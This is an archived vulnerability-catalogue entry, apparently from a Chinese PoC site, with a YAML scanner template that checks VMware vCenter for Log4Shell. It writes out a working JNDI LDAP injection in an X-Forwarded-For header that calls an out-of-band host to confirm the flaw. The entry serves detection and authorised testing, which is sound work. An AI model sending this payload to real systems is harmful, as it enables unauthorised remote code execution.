---
title: 'vmware-vcenter-log4j-jndi-rce: VMware VCenter - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: vmware
product: vmware-vcenter
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/vmware-vcenter-log4j-jndi-rce.yaml
biupoc_url: https://poc.biu.life/ti/H0YDU52gFc3_fpkIhGCK6wiSyIN5gleheGSsfYgABcxJQgmcCxCBno5RLf725W1iG1jQdhRoCSLdplE3WcVC6TSXedjDZTq4JlFfn03CKxtOEWWwQLcM_xerXZUAko46Ri52nQ
references:
- https://github.com/reewardius/log4shell-templates/blob/main/vmware-vcenter-log4j-jndi-rce.yaml
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://www.invicti.com/web-application-vulnerabilities/vmware-vcenter-log4shell-rce
- https://www.sprocketsecurity.com/blog/how-to-exploit-log4j-vulnerabilities-in-vmware-vcenter
- https://www.rapid7.com/blog/post/2021/12/10/widespread-exploitation-of-critical-remote-code-execution-in-apache-log4j/
- https://kb.vmware.com/s/article/87081
- https://github.com/projectdiscovery/nuclei-templates/issues/3329
- https://www.hackingtutorials.org/exploit-tutorials/log4shell-vmware-vcenter-server-cve-2021-44228/
- https://www.thestack.technology/vmware-log4j-exposure-attack-log4shell/
---

# vmware-vcenter-log4j-jndi-rce: VMware VCenter - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/H0YDU52gFc3_fpkIhGCK6wiSyIN5gleheGSsfYgABcxJQgmcCxCBno5RLf725W1iG1jQdhRoCSLdplE3WcVC6TSXedjDZTq4JlFfn03CKxtOEWWwQLcM_xerXZUAko46Ri52nQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：vmware-vcenter
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

VMware VCenter is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.

## PoC

```yaml
id: vmware-vcenter-log4j-jndi-rce

info:
  name: VMware VCenter - Remote Code Execution (Apache Log4j)
  author: _0xf4n9x_
  severity: critical
  verifed: true
  description: |
    VMware VCenter is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.
  reference:
    - https://www.vmware.com/security/advisories/VMSA-2021-0028.html
    - https://github.com/advisories/GHSA-jfh8-c2jp-5v3q
    - https://twitter.com/tnpitsecurity/status/1469429810216771589
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  tags: cve,cve2021,rce,jndi,log4j,vcenter,vmware
  created: 2023/07/02

set:
  oob: oob()
  oobDNS: oob.DNS
rules:
  r0:
    request:
      method: GET
      path: /websso/SAML2/SSO/vsphere.local?SAMLRequest=
      headers:
        X-Forwarded-For: "${jndi:ldap://{{oobDNS}}}"
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_vmware-vcenter-log4j-jndi-rce-vmware-vcenter-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_vmware-vcenter-log4j-jndi-rce-vmware-vcenter-remote-code-execution-apache-log4j.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/vmware-vcenter-log4j-jndi-rce.yaml
- https://github.com/reewardius/log4shell-templates/blob/main/vmware-vcenter-log4j-jndi-rce.yaml
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://www.invicti.com/web-application-vulnerabilities/vmware-vcenter-log4shell-rce
- https://www.sprocketsecurity.com/blog/how-to-exploit-log4j-vulnerabilities-in-vmware-vcenter
- https://www.rapid7.com/blog/post/2021/12/10/widespread-exploitation-of-critical-remote-code-execution-in-apache-log4j/
- https://kb.vmware.com/s/article/87081
- https://github.com/projectdiscovery/nuclei-templates/issues/3329
- https://www.hackingtutorials.org/exploit-tutorials/log4shell-vmware-vcenter-server-cve-2021-44228/
- https://www.thestack.technology/vmware-log4j-exposure-attack-log4shell/
